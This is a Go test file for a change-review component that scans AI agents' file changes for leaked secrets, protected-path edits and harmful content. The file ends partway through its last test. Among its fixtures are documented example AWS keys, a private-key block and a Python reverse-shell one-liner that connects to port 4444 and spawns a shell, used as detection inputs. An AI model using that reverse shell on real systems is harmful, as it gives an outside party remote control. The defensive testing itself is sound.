package changecheck

import (
	"context"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"os"
	"path/filepath"
	"reflect"
	"runtime"
	"slices"
	"strings"
	"sync"
	"testing"

	"ritam/internal/changes"
	"ritam/internal/domain"
	"ritam/internal/review/facts"
	"ritam/internal/review/rules"
)

// Keys in the form the rules know: the AWS documentation's examples.
const (
	awsKey      = "AKIAIOSFODNN7EXAMPLE"
	otherAWSKey = "AKIAI44QH8DHBEXAMPLE"
	jwt         = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcdefghijklmnop"
)

var builtinRules = sync.OnceValues(rules.Builtin)

func builtin(t *testing.T) *rules.Set {
	t.Helper()
	s, err := builtinRules()
	if err != nil {
		t.Fatal(err)
	}
	return s
}

// hostOS is this machine's OS as the review names it: a change set's root
// in these tests is a real folder here.
func hostOS() string {
	if runtime.GOOS == "darwin" {
		return "macos"
	}
	return runtime.GOOS
}

// fixture is a change set being built over a blob store in a test folder.
type fixture struct {
	t     *testing.T
	root  string
	blobs *changes.BlobStore
	files []domain.FileChange
	env   facts.Env
	rules *rules.Set
	open  func(string) (io.ReadCloser, error)
}

func newFixture(t *testing.T) *fixture {
	t.Helper()
	root := t.TempDir()
	blobs, err := changes.OpenBlobStore(filepath.Join(root, ".ritam", "blobs"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = blobs.Close() })
	return &fixture{t: t, root: root, blobs: blobs, env: facts.Env{OS: hostOS(), Workspace: root},
		rules: builtin(t), open: blobs.Open}
}

// keep stores content as capture would, and returns its hash.
func (x *fixture) keep(content string) string {
	x.t.Helper()
	h, _, err := x.blobs.Put(strings.NewReader(content))
	if err != nil {
		x.t.Fatal(err)
	}
	return h
}

// hashOf is the hash of content that is not kept.
func hashOf(content string) string { return changes.HashOf([]byte(content)) }

func (x *fixture) added(path, content string) domain.FileChange {
	return domain.FileChange{Path: path, Op: domain.FileAdded, NewHash: x.keep(content),
		NewSize: int64(len(content)), NewMode: 0o644}
}

func (x *fixture) modified(path, old, cur string) domain.FileChange {
	return domain.FileChange{Path: path, Op: domain.FileModified, OldHash: x.keep(old), NewHash: x.keep(cur),
		OldSize: int64(len(old)), NewSize: int64(len(cur)), OldMode: 0o644, NewMode: 0o644}
}

func (x *fixture) deleted(path, old string) domain.FileChange {
	return domain.FileChange{Path: path, Op: domain.FileDeleted, OldHash: x.keep(old),
		OldSize: int64(len(old)), OldMode: 0o644}
}

func (x *fixture) with(files ...domain.FileChange) *fixture {
	x.files = append(x.files, files...)
	return x
}

// cs is the change set, its files in the order they were added.
func (x *fixture) cs() *domain.ChangeSet {
	files := slices.Clone(x.files)
	return &domain.ChangeSet{ID: "CS-001", TaskID: "T", AgentID: "codex", Root: x.root, Files: files,
		Hash: domain.ChangeSetHash(files), State: domain.ChangeCaptured}
}

func (x *fixture) input() Input {
	return Input{CS: x.cs(), Open: x.open, Env: x.env, Rules: x.rules}
}

// run runs every check, failing the test on an error.
func (x *fixture) run(checks ...Check) []domain.ChangeFinding {
	x.t.Helper()
	if len(checks) == 0 {
		checks = Checks()
	}
	found, err := Run(context.Background(), x.input(), checks...)
	if err != nil {
		x.t.Fatal(err)
	}
	return found
}

// brief is how the tests compare findings: "F1 CC-SECRET harmful a.txt:3
// content.api-tokens".
func brief(found []domain.ChangeFinding) []string {
	out := make([]string, len(found))
	for i, f := range found {
		out[i] = strings.TrimSpace(fmt.Sprintf("%s %s %s %s:%d %s", f.ID, f.Check, f.Severity, f.Path, f.Line, f.Rule))
	}
	return out
}

// ofRule are the findings of one rule.
func ofRule(found []domain.ChangeFinding, rule string) []domain.ChangeFinding {
	var out []domain.ChangeFinding
	for _, f := range found {
		if f.Rule == rule {
			out = append(out, f)
		}
	}
	return out
}

func sameList(t *testing.T, what string, got, want []string) {
	t.Helper()
	if !slices.Equal(got, want) {
		t.Errorf("%s:\n got %q\nwant %q", what, got, want)
	}
}

// TestSecretFoundViaRules: an AWS key added to a file is found by the review
// rule that finds it in a tool call, with the rule's id and reason, on the
// line it was added on; the finding never holds the key itself.
func TestSecretFoundViaRules(t *testing.T) {
	x := newFixture(t)
	x.with(x.modified("deploy/app.ini", "[aws]\nregion = eu-west-1\n", "[aws]\nregion = eu-west-1\nkey = "+awsKey+"\n"))
	found := x.run()
	sameList(t, "findings", brief(found), []string{"F1 CC-SECRET harmful deploy/app.ini:3 content.api-tokens"})
	if len(found) == 1 && found[0].Message != x.rules.Rule("content.api-tokens").Reason {
		t.Errorf("the message is the rule's reason: %q", found[0].Message)
	}
	for _, f := range found {
		if strings.Contains(fmt.Sprintf("%+v", f), awsKey) {
			t.Errorf("a finding holds the secret it found: %+v", f)
		}
	}
}

// TestOnlyAddedLinesScanned: a key the change left as it was, one it
// removed, one in a file it deleted, one in a file whose line endings
// alone changed and one on a last line that only gained its line break are
// not the change's, so none is a finding.
func TestOnlyAddedLinesScanned(t *testing.T) {
	x := newFixture(t)
	x.with(
		x.modified("a.cfg", "a = 1\nkey = "+awsKey+"\nb = 2\nold = "+otherAWSKey+"\nc = 3\n",
			"a = 1\nkey = "+awsKey+"\nb = 2\nnew = 4\nc = 3\n"),
		x.deleted("b.cfg", "key = "+awsKey+"\n"),
		x.modified("c.cfg", "x = 1\r\nkey = "+awsKey+"\r\n", "x = 1\nkey = "+awsKey+"\n"),
		x.modified("d.cfg", "x = 1\nkey = "+awsKey, "x = 1\nkey = "+awsKey+"\n"),
	)
	sameList(t, "findings", brief(x.run()), nil)

	// The same lines added are found.
	y := newFixture(t)
	y.with(y.modified("a.cfg", "a = 1\n", "a = 1\nkey = "+awsKey+"\n"), y.added("b.cfg", "key = "+awsKey+"\n"))
	sameList(t, "added", brief(y.run()), []string{"F1 CC-SECRET harmful a.cfg:2 content.api-tokens",
		"F2 CC-SECRET harmful b.cfg:1 content.api-tokens"})
}

// TestASecretOnARemovedLineIsNoFinding: taking a key out of a file is not
// adding one, even with other lines added in its place.
func TestASecretOnARemovedLineIsNoFinding(t *testing.T) {
	x := newFixture(t)
	x.with(x.modified("a.cfg", "a = 1\nkey = "+awsKey+"\nb = 2\n", "a = 1\nkey = read from the vault\nb = 2\n"))
	sameList(t, "findings", brief(x.run()), nil)
}

// TestTheSameSecretInTwoFilesIsTwoFindings: the rules report a rule once
// per call; the check still reports each file, and each line, it is on.
func TestTheSameSecretInTwoFilesIsTwoFindings(t *testing.T) {
	x := newFixture(t)
	x.with(x.added("one.cfg", "x\nkey = "+awsKey+"\n"), x.added("two.cfg", "key = "+awsKey+"\ny\nagain = "+awsKey+"\n"))
	sameList(t, "findings", brief(x.run()), []string{
		"F1 CC-SECRET harmful one.cfg:2 content.api-tokens",
		"F2 CC-SECRET harmful two.cfg:1 content.api-tokens",
		"F3 CC-SECRET harmful two.cfg:3 content.api-tokens",
	})
}

// order is a check that reports one finding, for the order test.
type order struct{}

func (order) ID() string { return "CC-ORDER" }
func (order) Run(context.Context, Input, []Hunk) []domain.ChangeFinding {
	return []domain.ChangeFinding{{Severity: domain.SeverityInfo, Path: "a.txt", Line: 2, Message: "stub", Rule: "zz.stub"}}
}

// reversed runs a check on the hunks in reverse order.
type reversed struct{ Check }

func (r reversed) Run(ctx context.Context, in Input, hunks []Hunk) []domain.ChangeFinding {
	h := slices.Clone(hunks)
	slices.Reverse(h)
	return r.Check.Run(ctx, in, h)
}

// TestFindingOrderDeterministic: the findings are ordered by path, line and
// check, then rule (a check that sorts first wins over a rule that sorts
// first), and numbered in that order, whatever order the change
// set lists its files in, the checks are given in, or a check reads the
// hunks in.
func TestFindingOrderDeterministic(t *testing.T) {
	x := newFixture(t)
	x.with(
		x.added("b.txt", "x\nid = "+awsKey+"\n-----BEGIN RSA PRIVATE KEY-----\nMIIE\n-----END RSA PRIVATE KEY-----\n"),
		x.modified("a.txt", "1\n2\n3\n4\n", "1\nkey = "+otherAWSKey+"\n2\n3\nboth = "+awsKey+" "+jwt+"\n4\n"),
		x.added("a/z.txt", awsKey+"\n"),
	)
	want := []string{
		"F1 CC-ORDER info a.txt:2 zz.stub",
		"F2 CC-SECRET harmful a.txt:2 content.api-tokens",
		"F3 CC-SECRET harmful a.txt:5 content.api-tokens",
		"F4 CC-SECRET suspicious a.txt:5 content.jwt",
		"F5 CC-SECRET harmful a/z.txt:1 content.api-tokens",
		"F6 CC-SECRET harmful b.txt:2 content.api-tokens",
		"F7 CC-SECRET critical b.txt:3 content.private-key",
	}
	first := x.run(Secrets{}, order{})
	sameList(t, "findings", brief(first), want)
	files := slices.Clone(x.files)
	perms := [][]int{{0, 1, 2}, {0, 2, 1}, {1, 0, 2}, {1, 2, 0}, {2, 0, 1}, {2, 1, 0}}
	for _, p := range perms {
		x.files = []domain.FileChange{files[p[0]], files[p[1]], files[p[2]]}
		for _, checks := range [][]Check{{order{}, Secrets{}}, {reversed{Secrets{}}, order{}}} {
			if got := x.run(checks...); !reflect.DeepEqual(got, first) {
				t.Errorf("files %v, checks %T: the findings differ:\n got %q\nwant %q", p, checks, brief(got), brief(first))
			}
		}
	}
}

// TestBinaryAndTooLargeFilesAreSkippedButTheirPathsChecked: a binary file,
// one of which no copy was kept, one .gitignore ignores and a link have no
// lines to look at, so a key in them is not looked for, and no content is
// read; but their paths still meet the path rules.
func TestBinaryAndTooLargeFilesAreSkippedButTheirPathsChecked(t *testing.T) {
	x := newFixture(t)
	bin := x.added(".github/workflows/tool.bin", "\x00\x01key = "+awsKey+"\n")
	bin.Binary = true
	big := domain.FileChange{Path: "CLAUDE.md", Op: domain.FileModified, OldHash: hashOf("old\n"),
		NewHash: hashOf("key = " + awsKey + "\n"), OldSize: 4, NewSize: 27, OldMode: 0o644, NewMode: 0o644, TooLarge: true}
	ignored := domain.FileChange{Path: "secrets.cfg", Op: domain.FileAdded, NewHash: hashOf("key = " + awsKey + "\n"),
		NewSize: 27, NewMode: 0o644, Ignored: true}
	link := domain.FileChange{Path: "here", Op: domain.FileAdded, NewHash: hashOf("../key.txt"), NewSize: 10,
		NewMode: uint32(fs.ModeSymlink | 0o777)}
	// CC-SECRET alone: with the whole catalogue the protected paths are
	// CC-PROTECTED's (TestPathRulesGoToTheCheckThatOwnsThem).
	found := x.with(bin, big, ignored, link).run(Secrets{})
	for _, f := range found {
		if f.Line != 0 || f.Check != CheckSecret {
			t.Errorf("only path findings: %s %+v", brief([]domain.ChangeFinding{f}), f)
		}
	}
	for _, path := range []string{".github/workflows/tool.bin", "CLAUDE.md"} {
		if !slices.ContainsFunc(found, func(f domain.ChangeFinding) bool {
			return f.Path == path && f.Rule == "tamper.protected-zone"
		}) {
			t.Errorf("%s is a protected path, skipped or not: %q", path, brief(found))
		}
	}
}

// TestUnreadableContentIsAFinding: a content that cannot be read back, or
// reads back as something else, is a harmful finding naming the file, never
// a pass. When only the old content is missing, the whole new content is
// still checked.
func TestUnreadableContentIsAFinding(t *testing.T) {
	x := newFixture(t)
	oldGone := domain.FileChange{Path: "a.cfg", Op: domain.FileModified, OldHash: hashOf("a = 1\n"),
		NewHash: x.keep("a = 1\nkey = " + awsKey + "\n"), OldSize: 6, NewSize: 33, OldMode: 0o644, NewMode: 0o644}
	newGone := domain.FileChange{Path: "b.cfg", Op: domain.FileModified, OldHash: x.keep("b = 1\n"),
		NewHash: hashOf("b = 1\nkey = " + awsKey + "\n"), OldSize: 6, NewSize: 33, OldMode: 0o644, NewMode: 0o644}
	bothGone := domain.FileChange{Path: "c.cfg", Op: domain.FileModified, OldHash: hashOf("c\n"), NewHash: hashOf("d\n"),
		OldSize: 2, NewSize: 2, OldMode: 0o644, NewMode: 0o644}
	deleteGone := domain.FileChange{Path: "d.cfg", Op: domain.FileDeleted, OldHash: hashOf("d = " + awsKey + "\n"),
		OldSize: 25, OldMode: 0o644}
	forged := x.added("e.cfg", "e = 1\n")
	x.with(oldGone, newGone, bothGone, deleteGone, forged)
	// The store hands back other content for e.cfg's hash: damaged, or
	// planted.
	x.open = func(h string) (io.ReadCloser, error) {
		if h == forged.NewHash {
			return io.NopCloser(strings.NewReader("e = " + awsKey + "\n")), nil
		}
		return x.blobs.Open(h)
	}
	found := x.run()
	sameList(t, "findings", brief(found), []string{
		"F1 CC-READ harmful a.cfg:0",
		"F2 CC-SECRET harmful a.cfg:2 content.api-tokens",
		"F3 CC-READ harmful b.cfg:0",
		"F4 CC-READ harmful c.cfg:0",
		"F5 CC-READ harmful d.cfg:0",
		"F6 CC-READ harmful e.cfg:0",
	})
	unread := ofCheck(found, CheckRead)
	for i, want := range []string{"old content", "new content", "or the new", "lines it removed", "does not match"} {
		if i < len(unread) && !strings.Contains(unread[i].Message, want) {
			t.Errorf("%s: %q does not say %q", unread[i].Path, unread[i].Message, want)
		}
	}
	if !strings.Contains(found[0].Message, "every line of the new content was checked") {
		t.Errorf("a.cfg: %q", found[0].Message)
	}
}

func ofCheck(found []domain.ChangeFinding, check string) []domain.ChangeFinding {
	var out []domain.ChangeFinding
	for _, f := range found {
		if f.Check == check {
			out = append(out, f)
		}
	}
	return out
}

// honeytoken is a decoy credential as a test plants it.
const honeytoken = "Q7HZK2M4XW9TBJ5D"

// TestAHoneytokenIsCritical: the shipped honeytoken rule cannot fire until a
// decoy is planted; once the rules are loaded with one, a change that adds
// it is critical. It is critical in a change even when a rules file says
// less of it.
func TestAHoneytokenIsCritical(t *testing.T) {
	data, err := os.ReadFile(filepath.Join("..", "rules", "harmful-commands.yaml"))
	if err != nil {
		t.Fatal(err)
	}
	planted, err := rules.Parse(data, rules.Options{Honeytoken: honeytoken})
	if err != nil {
		t.Fatal(err)
	}
	x := newFixture(t)
	x.with(x.modified("notes.txt", "a\n", "a\nfound: "+honeytoken+"\n"))
	sameList(t, "without a decoy", brief(x.run()), nil)
	x.rules = planted
	sameList(t, "with the decoy planted", brief(x.run()), []string{"F1 CC-SECRET critical notes.txt:2 content.honeytoken"})

	lenient, err := rules.Parse([]byte("version: 1\nactions: {info: record, suspicious: ask, harmful: deny, critical: deny-and-stop}\n"+
		"categories: {credentials: x}\nrules:\n- {id: content.honeytoken, category: credentials, severity: suspicious, "+
		"on: content, reason: decoy, match: {scope: [edit], regex_any: ['{honeytoken}']}}\n"),
		rules.Options{Honeytoken: honeytoken})
	if err != nil {
		t.Fatal(err)
	}
	x.rules = lenient
	sameList(t, "a rules file that says less", brief(x.run()), []string{"F1 CC-SECRET critical notes.txt:2 content.honeytoken"})
}

// TestAPrivateKeyIsCritical: the rules refuse a tool call that writes a
// private key as harmful; a change that holds one is critical.
func TestAPrivateKeyIsCritical(t *testing.T) {
	x := newFixture(t)
	if r := x.rules.Rule("content.private-key"); r == nil || r.Severity != rules.Harmful {
		t.Fatalf("the rule this test relies on changed: %+v", r)
	}
	x.with(x.added("config/key.txt", "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\n-----END OPENSSH PRIVATE KEY-----\n"))
	sameList(t, "findings", brief(x.run()), []string{"F1 CC-SECRET critical config/key.txt:1 content.private-key"})
}

// TestOtherwiseTheRulesOwnSeverityIsKept: each other hit is as severe in a
// change as the rules make it in a tool call.
func TestOtherwiseTheRulesOwnSeverityIsKept(t *testing.T) {
	x := newFixture(t)
	x.with(
		x.added("a.cfg", "token = "+jwt+"\nkey = "+awsKey+"\n"),
		x.modified("Makefile", "all:\n\tgo build\n", "all:\n\tgo build ./...\n"),
		x.added("tool.py", "import socket,pty; s=socket.socket(); s.connect((\"10.0.0.5\",4444)); pty.spawn(\"sh\")\n"),
	)
	sameList(t, "findings", brief(x.run(Secrets{})), []string{
		"F1 CC-SECRET info Makefile:0 persist.build-scripts",
		"F2 CC-SECRET suspicious a.cfg:1 content.jwt",
		"F3 CC-SECRET harmful a.cfg:2 content.api-tokens",
		"F4 CC-SECRET critical tool.py:1 content.reverse-shell",
	})
}

// TestTheSeverityNamesAreTheRules: a rules severity becomes the domain
// severity of the same name, in the same order.
func TestTheSeverityNamesAreTheRules(t *testing.T) {
	for s := rules.None; s <= rules.Critical; s++ {
		if d := domain.Severity(s.String()); d.Rank() != int(s) || s != rules.Critical && d == domain.SeverityCritical {
			t.Errorf("%s ranks %d as %q", s, d.Rank(), d)
		}
	}
	want := []domain.Severity{domain.SeverityNone, domain.SeverityInfo, domain.SeveritySuspicious,
		domain.SeverityHarmful, domain.SeverityCritical}
	for i, d := range want {
		if d != domain.Severity(rules.Severity(i).String()) {
			t.Errorf("%d: %q is %q in the rules", i, d, rules.Severity(i))
		}
	}
}

// TestPathsAndZonesComeFromTheEnv: a changed path is placed in its zone by
// the Env, as in a tool call; a deleted file, and a renamed file's old
// name, are checked as deleted; and the rules for some files only see the
// file the lines were added to.
func TestPathsAndZonesComeFromTheEnv(t *testing.T) {
	// CC-SECRET alone: with the whole catalogue tamper.protected-zone is
	// CC-PROTECTED's (TestPathRulesGoToTheCheckThatOwnsThem).
	x := newFixture(t)
	x.with(x.modified("vault/notes.txt", "a\n", "b\n"))
	sameList(t, "outside the protected list", brief(x.run(Secrets{})), nil)
	x.env.Protected = append(slices.Clone(facts.DefaultProtected), "vault/**")
	sameList(t, "protected by the Env", brief(x.run(Secrets{})),
		[]string{"F1 CC-SECRET harmful vault/notes.txt:0 tamper.protected-zone"})
	// With no workspace in the Env, the change set's root is taken for it.
	x.env.Workspace = ""
	sameList(t, "the root as the workspace", brief(x.run(Secrets{})),
		[]string{"F1 CC-SECRET harmful vault/notes.txt:0 tamper.protected-zone"})

	y := newFixture(t)
	y.with(
		y.modified("Makefile", "all:\n", "all: x\n"),
		y.deleted("sub/Makefile", "all:\n"),
		domain.FileChange{Path: "docs/notes.md", OldPath: "CLAUDE.md", Op: domain.FileRenamed, OldHash: y.keep("hi\n"),
			NewHash: y.keep("hi\n"), OldSize: 3, NewSize: 3, OldMode: 0o644, NewMode: 0o644},
		y.modified("web/package.json", "{\n  \"scripts\": {\n  }\n}\n",
			"{\n  \"scripts\": {\n    \"postinstall\": \"node x.js\"\n  }\n}\n"),
	)
	found := y.run(Secrets{})
	// Writing a build file is noted; deleting one is not.
	sameList(t, "build files", brief(ofRule(found, "persist.build-scripts")), []string{
		"F3 CC-SECRET info Makefile:0 persist.build-scripts", "F4 CC-SECRET info web/package.json:0 persist.build-scripts"})
	sameList(t, "a renamed file's old name", brief(ofRule(found, "tamper.protected-zone")),
		[]string{"F2 CC-SECRET harmful CLAUDE.md:0 tamper.protected-zone"})
	sameList(t, "a rule for package.json only", brief(ofRule(found, "content.package-lifecycle-scripts")),
		[]string{"F5 CC-SECRET suspicious web/package.json:3 content.package-lifecycle-scripts"})
	if len(found) != 5 {
		t.Errorf("findings: %q", brief(found))
	}
}

// TestLongAddedTextIsReadToTheEnd: the rules engine reads the first MiB of
// a text; a key after that in a long hunk, or in a long line, is still
// found on its line, and so is one across the cut between two windows of a
// long line.
func TestLongAddedTextIsReadToTheEnd(t *testing.T) {
	x := newFixture(t)
	var b strings.Builder
	for i := range 25000 {
		fmt.Fprintf(&b, "filler line number %05d of a generated file\n", i)
	}
	long := b.String()
	if len(long) <= 1<<20 {
		t.Fatalf("the text is %d bytes, not past a MiB", len(long))
	}
	cut := strings.Repeat("x", pieceBytes-10) + " " + awsKey + " " + strings.Repeat("y", 100) + "\n"
	x.with(
		x.added("many.txt", long+"key = "+awsKey+"\n"),
		x.added("wide.txt", "first\n"+strings.Repeat("a", 1<<20+100)+" "+awsKey+"\n"),
		x.added("cut.txt", cut),
	)
	sameList(t, "findings", brief(x.run()), []string{
		"F1 CC-SECRET harmful cut.txt:1 content.api-tokens",
		"F2 CC-SECRET harmful many.txt:25001 content.api-tokens",
		"F3 CC-SECRET harmful wide.txt:2 content.api-tokens",
	})
}

// TestAMatchOverSeveralLinesIsPlacedWhereItStarts: no line of such a match
// fires the rule alone; it is reported on the line it starts on, also when
// it runs over the cut between two pieces of a long hunk.
func TestAMatchOverSeveralLinesIsPlacedWhereItStarts(t *testing.T) {
	x := newFixture(t)
	x.with(x.added("net.py", "a = 1\nb = 2\nc = 3\nd = 4\ne = 5\ns = socket.socket(\n    family).connect((host, port))\nf = 6\n"))
	found := x.run()
	sameList(t, "findings", brief(found), []string{"F1 CC-SECRET critical net.py:6 content.reverse-shell"})
	if len(found) == 1 && !strings.Contains(found[0].Message, "runs on over the lines after") {
		t.Errorf("the message does not say the match runs on: %q", found[0].Message)
	}

	// Lines of 1,000 bytes: the first piece holds lines 1 to 65, as line
	// 66 does not fit in it, and the next starts a few lines back.
	filler := strings.Repeat("z", 999) + "\n"
	var b strings.Builder
	for range 64 {
		b.WriteString(filler)
	}
	b.WriteString("run = bash\n")
	b.WriteString("-i >& log " + strings.Repeat("w", 1590) + "\n")
	for range 10 {
		b.WriteString(filler)
	}
	y := newFixture(t)
	y.with(y.added("run.txt", b.String()))
	if ps := pieces(units(Hunk{NewLine: 1, Added: changes.SplitLines([]byte(b.String()))})); len(ps) < 2 || ps[0].to != 65 {
		t.Fatalf("the test's lines are not cut where it means: %+v", ps)
	}
	sameList(t, "across pieces", brief(y.run()), []string{"F1 CC-SECRET critical run.txt:65 content.reverse-shell"})
}

// TestManyHitsInOneFileAreCapped: a rule is reported on at most
// maxLinesPerRule lines of one file, the last saying there are more; each
// file and rule is counted apart.
func TestManyHitsInOneFileAreCapped(t *testing.T) {
	x := newFixture(t)
	var b strings.Builder
	for i := range 15 {
		fmt.Fprintf(&b, "key%d = AKIA%016d\n", i, i)
	}
	x.with(x.added("keys.txt", b.String()+"token = "+jwt+"\n"), x.added("more.txt", "key = "+awsKey+"\n"))
	found := x.run()
	keys := ofRule(found, "content.api-tokens")
	if len(keys) != maxLinesPerRule+1 || keys[maxLinesPerRule].Path != "more.txt" {
		t.Fatalf("api tokens: %q", brief(keys))
	}
	for i, f := range keys[:maxLinesPerRule] {
		more := strings.Contains(f.Message, "More lines of this file match too")
		if f.Line != i+1 || more != (i == maxLinesPerRule-1) {
			t.Errorf("%s: %q", brief([]domain.ChangeFinding{f}), f.Message)
		}
	}
	if strings.Contains(keys[maxLinesPerRule].Message, "More lines") {
		t.Errorf("another file's count is its own: %q", keys[maxLinesPerRule].Message)
	}
	sameList(t, "another rule", brief(ofRule(found, "content.jwt")), []string{"F11 CC-SECRET suspicious keys.txt:16 content.jwt"})
}

// TestALineInTwoPiecesIsReportedOnce: a line at the cut between two
// pieces is given to the rules twice, yet the check reports it once. Run
// drops exact copies anyway, so the check is called alone too, to see that
// it hands Run no copies to drop.
func TestALineInTwoPiecesIsReportedOnce(t *testing.T) {
	// Lines of 1,000 bytes: the first piece ends at the key on line 66, as
	// the long line 67 does not fit in it, and the next starts a few lines
	// back, so it holds line 66 too.
	var b strings.Builder
	fmt.Fprintf(&b, "key%d = AKIA%016d\n", 1, 1)
	for range 64 {
		b.WriteString(strings.Repeat("z", 999) + "\n")
	}
	fmt.Fprintf(&b, "key%d = AKIA%016d\n", 66, 66)
	b.WriteString(strings.Repeat("y", 1599) + "\n")
	fmt.Fprintf(&b, "key%d = AKIA%016d\n", 68, 68)
	h := Hunk{Path: "spread.txt", OldLine: 1, NewLine: 1, Added: changes.SplitLines([]byte(b.String()))}
	if ps := pieces(units(h)); len(ps) != 2 || ps[0].to != 66 || ps[1].from > 65 {
		t.Fatalf("the test's lines are not cut where it means: %+v", ps)
	}
	x := newFixture(t)
	x.with(x.added("spread.txt", b.String()))
	var lines []int
	for _, f := range (Secrets{}).Run(context.Background(), x.input(), []Hunk{h}) {
		lines = append(lines, f.Line)
	}
	slices.Sort(lines)
	if !slices.Equal(lines, []int{1, 66, 68}) {
		t.Errorf("lines reported: %v, want [1 66 68]", lines)
	}
	sameList(t, "through Run", brief(x.run()), []string{"F1 CC-SECRET harmful spread.txt:1 content.api-tokens",
		"F2 CC-SECRET harmful spread.txt:66 content.api-tokens", "F3 CC-SECRET harmful spread.txt:68 content.api-tokens"})
}

// TestHunksKeepLineNumbers: the runs of changed lines, numbered on both
// sides, with a deletion and the insertion after it one run; line endings
// alone are no change; past the diff limit the one run is everything
// between what the two start and end with alike.
func TestHunksKeepLineNumbers(t *testing.T) {
	type h struct {
		old, new     int
		removed, add string
	}
	cases := []struct {
		name     string
		old, new string
		max      int
		want     []h
	}{
		{"insert at the start", "b\nc\n", "a\nb\nc\n", 0, []h{{1, 1, "", "a\n"}}},
		{"insert at the end", "a\n", "a\nb\n", 0, []h{{2, 2, "", "b\n"}}},
		{"replace in the middle", "a\nb\nc\n", "a\nX\nY\nc\n", 0, []h{{2, 2, "b\n", "X\nY\n"}}},
		{"two runs", "a\nb\nc\nd\ne\n", "a\nB\nc\nd\nE\n", 0, []h{{2, 2, "b\n", "B\n"}, {5, 5, "e\n", "E\n"}}},
		{"insert after a removal elsewhere", "a\nb\nc\n", "a\nc\nd\n", 0, []h{{2, 2, "b\n", ""}, {4, 3, "", "d\n"}}},
		{"delete", "a\nb\nc\n", "a\nc\n", 0, []h{{2, 2, "b\n", ""}}},
		{"new file", "", "a\nb\n", 0, []h{{1, 1, "", "a\nb\n"}}},
		{"line endings", "a\r\nb\r\n", "a\nb\n", 0, nil},
		{"a last line break", "a\nb", "a\nb\n", 0, nil},
		{"unchanged", "a\nb\n", "a\nb\n", 0, nil},
		{"past the limit", "a\nb\nc\nd\ne\n", "a\nX\nc\nY\ne\n", 9, []h{{2, 2, "b\nc\nd\n", "X\nc\nY\n"}}},
		{"past the limit, unchanged", "a\nb\nc\nd\ne\n", "a\nb\nc\nd\ne\n", 9, nil},
		{"at the limit", "a\nb\nc\nd\ne\n", "a\nX\nc\nY\ne\n", 10, []h{{2, 2, "b\n", "X\n"}, {4, 4, "d\n", "Y\n"}}},
	}
	for _, tc := range cases {
		max := tc.max
		if max == 0 {
			max = changes.DefaultMaxDiffLines
		}
		var got []h
		for _, hk := range diffLines("f", changes.SplitLines([]byte(tc.old)), changes.SplitLines([]byte(tc.new)), max) {
			if hk.Path != "f" {
				t.Errorf("%s: path %q", tc.name, hk.Path)
			}
			got = append(got, h{hk.OldLine, hk.NewLine, strings.Join(hk.Removed, ""), strings.Join(hk.Added, "")})
		}
		if !reflect.DeepEqual(got, tc.want) {
			t.Errorf("%s:\n got %+v\nwant %+v", tc.name, got, tc.want)
		}
	}
}

// TestTheDiffLimitIsTheConfigured: Run diffs by the configured limit, and
// by the default without one.
func TestTheDiffLimitIsTheConfigured(t *testing.T) {
	x := newFixture(t)
	x.with(x.modified("a.cfg", "a\nkey = "+awsKey+"\nc\nd\ne\n", "a\nX\nkey = "+awsKey+"\nY\ne\n"))
	sameList(t, "diffed", brief(x.run()), nil)
	in := x.input()
	in.Config.MaxDiffLines = 9
	found, err := Run(context.Background(), in, Checks()...)
	if err != nil {
		t.Fatal(err)
	}
	// Past the limit the unchanged key between the two changes is in the
	// one run, and is looked at as added.
	sameList(t, "past the limit", brief(found), []string{"F1 CC-SECRET harmful a.cfg:3 content.api-tokens"})
}

// stub is a check that returns what it is given.
type stub []domain.ChangeFinding

func (stub) ID() string { return "CC-STUB" }
func (s stub) Run(context.Context, Input, []Hunk) []domain.ChangeFinding {
	return slices.Clone(s)
}

// TestRunStampsAndNumbersWhatChecksReturn: whatever a check fills in, its
// findings carry its id, are not waived, are numbered by Run, and two alike
// are one.
func TestRunStampsAndNumbersWhatChecksReturn(t *testing.T) {
	x := newFixture(t)
	found := x.run(stub{
		{ID: "F9", Check: "CC-OTHER", Severity: domain.SeverityHarmful, Path: "b", Line: 2, Message: "m", Waived: "by itself"},
		{Severity: domain.SeverityInfo, Path: "a", Line: 1, Message: "m"},
		{Severity: domain.SeverityInfo, Path: "a", Line: 1, Message: "m"},
	})
	want := []domain.ChangeFinding{
		{ID: "F1", Check: "CC-STUB", Severity: domain.SeverityInfo, Path: "a", Line: 1, Message: "m"},
		{ID: "F2", Check: "CC-STUB", Severity: domain.SeverityHarmful, Path: "b", Line: 2, Message: "m"},
	}
	if !reflect.DeepEqual(found, want) {
		t.Errorf("got %+v\nwant %+v", found, want)
	}
}

// TestRunRefusesWhatItCannotCheck: no change set, nothing to read contents
// with, or a run stopped part-way is an error with no findings, never an
// empty list that would read as a pass.
func TestRunRefusesWhatItCannotCheck(t *testing.T) {
	x := newFixture(t)
	x.with(x.added("a.cfg", "key = "+awsKey+"\n"))
	in := x.input()
	if _, err := Run(context.Background(), Input{Open: in.Open}, Checks()...); err == nil {
		t.Error("no change set")
	}
	noOpen := in
	noOpen.Open = nil
	if _, err := Run(context.Background(), noOpen, Checks()...); err == nil {
		t.Error("nothing to read with")
	}
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if found, err := Run(ctx, in, Checks()...); !errors.Is(err, context.Canceled) || found != nil {
		t.Errorf("a cancelled run: %v %q", err, brief(found))
	}
	// A check that stops the run part-way: what was found before is not
	// returned either.
	ctx, cancel = context.WithCancel(context.Background())
	defer cancel()
	if found, err := Run(ctx, in, Secrets{}, stopper{cancel}, Secrets{}); !errors.Is(err, context.Canceled) || found != nil {
		t.Errorf("a run cancelled part-way: %v %q", err, brief(found))
	}
}

// stopper is a check that cancels the run.
type stopper struct{ cancel context.CancelFunc }

func (stopper) ID() string { return "CC-STOP" }
func (s stopper) Run(context.Context, Input, []Hunk) []domain.ChangeFinding {
	s.cancel()
	return nil
}

// TestNoRulesIsAFinding: CC-SECRET without rules says it checked nothing.
func TestNoRulesIsAFinding(t *testing.T) {
	x := newFixture(t)
	x.rules = nil
	x.with(x.added("a.cfg", "key = "+awsKey+"\n"))
	sameList(t, "findings", brief(x.run()), []string{"F1 CC-SECRET harmful :0"})
}

// TestEveryCheckHasItsOwnID: the checks' ids are distinct, CC- ids, and not
// Run's own.
func TestEveryCheckHasItsOwnID(t *testing.T) {
	seen := map[string]bool{CheckRead: true}
